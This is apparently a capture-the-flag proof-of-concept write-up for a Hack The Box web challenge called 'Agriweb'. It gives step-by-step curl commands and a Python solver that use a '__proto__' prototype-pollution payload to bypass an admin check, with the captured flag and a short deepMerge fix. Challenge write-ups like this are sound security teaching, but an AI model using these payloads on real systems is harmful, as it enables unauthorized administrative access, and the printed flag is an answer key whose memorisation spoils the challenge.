# Agriweb :  POC.md

## Proof of Concept: Prototype Pollution → Admin Bypass

### Vulnerability
Prototype pollution in `deepMerge` at `routes/profile.js` allows an authenticated user to set `Object.prototype.isAdmin = true`, bypassing the `isAdmin` middleware and accessing `/challenge/admin`.

### Target
`http://154.57.164.78:31005/challenge`

### Required Tools
- `curl`
- `python3` (optional, for the automated solver)

---

## POC #1 :  Manual curl exploitation

### 1. Register
```bash
curl -s -X POST http://154.57.164.78:31005/challenge/api/register \
  -H 'Content-Type: application/json' \
  -d '{"username":"pocuser","email":"poc@test.com","password":"PocPass123"}'
```
Expected: `{"success":true,...}`

### 2. Login (save cookie)
```bash
rm -f poc_cookies.txt
curl -s -c poc_cookies.txt -X POST http://154.57.164.78:31005/challenge/api/login \
  -H 'Content-Type: application/json' \
  -d '{"username":"pocuser","password":"PocPass123"}'
```

### 3. Pollute prototype
```bash
curl -s -b poc_cookies.txt -X POST http://154.57.164.78:31005/challenge/api/profile \
  -H 'Content-Type: application/json' \
  -d '{"favoriteCrop":"wheat","experienceLevel":"intermediate","farmSize":501,"__proto__":{"isAdmin":true}}'
```
Expected: `{"success":true,"message":"Profile updated successfully",...}`

### 4. Access admin panel
```bash
curl -s -b poc_cookies.txt http://154.57.164.78:31005/challenge/admin
```
Expected: HTTP 200 with the admin dashboard HTML containing the flag.

### 5. Extract flag
```bash
curl -s -b poc_cookies.txt http://154.57.164.78:31005/challenge/admin | grep -oE 'HTB\{[^}]+\}'
```
Result: `HTB{pr0totyp3_p0llut10n_t0_4uth_byp4s5}`

---

## POC #2 :  Automated solver (Python)

Save as `solve_agriweb.py`:

```python
#!/usr/bin/env python3
"""
Agriweb PoC Solver
Exploits prototype pollution in /challenge/api/profile to bypass admin auth
and retrieve the flag from /challenge/admin.
"""
import sys
import re
import requests

BASE_URL = "http://154.57.164.78:31005/challenge"

def random_string(length=8):
    import random, string
    return ''.join(random.choice(string.ascii_letters + string.digits) for _ in range(length))

def main():
    username = random_string(8)
    password = random_string(8)
    session = requests.Session()

    print(f"[+] Registering user: {username}")
    r = session.post(f"{BASE_URL}/api/register", json={
        "username": username,
        "email": f"{username}@test.com",
        "password": password
    })
    if not r.json().get("success"):
        print("[-] Registration failed:", r.text)
        sys.exit(1)

    print(f"[+] Logging in as: {username}")
    r = session.post(f"{BASE_URL}/api/login", json={
        "username": username,
        "password": password
    })
    if not r.json().get("success"):
        print("[-] Login failed:", r.text)
        sys.exit(1)

    print("[+] Polluting Object.prototype with isAdmin=true")
    r = session.post(f"{BASE_URL}/api/profile", json={
        "favoriteCrop": "wheat",
        "experienceLevel": "intermediate",
        "farmSize": 501,
        "__proto__": {
            "isAdmin": True
        }
    })
    if not r.json().get("success"):
        print("[-] Profile update failed:", r.text)
        sys.exit(1)

    print("[+] Accessing /challenge/admin")
    r = session.get(f"{BASE_URL}/admin")
    if r.status_code != 200:
        print(f"[-] Admin access denied (HTTP {r.status_code})")
        sys.exit(1)

    match = re.search(r'HTB\{[^}]+\}', r.text)
    if match:
        print(f"[+] FLAG: {match.group()}")
        print("[+] Exploit successful.")
    else:
        print("[-] Flag not found in admin page")
        sys.exit(1)

if __name__ == "__main__":
    main()
```

Run:
```bash
python3 solve_agriweb.py
```
Expected output:
```
[+] Registering user: x7k2m9p1
[+] Logging in as: x7k2m9p1
[+] Polluting Object.prototype with isAdmin=true
[+] Accessing /challenge/admin
[+] FLAG: HTB{pr0totyp3_p0llut10n_t0_4uth_byp4s5}
[+] Exploit successful.
```

---

## POC #3 :  Negative test (verifying the fix)

After applying the remediation (filtering `__proto__`, `constructor`, `prototype` in `deepMerge`), repeat POC #1 Step 3. The profile update will still return `success`, but `req.user.isAdmin` will be `undefined` and Step 4 will return 403 / access denied. The flag will not be reachable.

---

## Evidence
| Step | Request | Expected Result |
|------|---------|-----------------|
| Register | `POST /challenge/api/register` | `{"success":true}` |
| Login | `POST /challenge/api/login` | `auth_token` cookie set |
| Pollute | `POST /challenge/api/profile` with `__proto__` | `{"success":true}` |
| Admin Access | `GET /challenge/admin` | HTTP 200, admin dashboard rendered |
| Flag | `grep HTB\{...\}` | `HTB{pr0totyp3_p0llut10n_t0_4uth_byp4s5}` |

### Root Cause Location
- File: `routes/profile.js`
- Function: `deepMerge`
- Missing guard: no filtering of `__proto__` / `constructor` / `prototype` keys

### Fix
```js
if (key === '__proto__' || key === 'constructor' || key === 'prototype') {
    continue;
}
```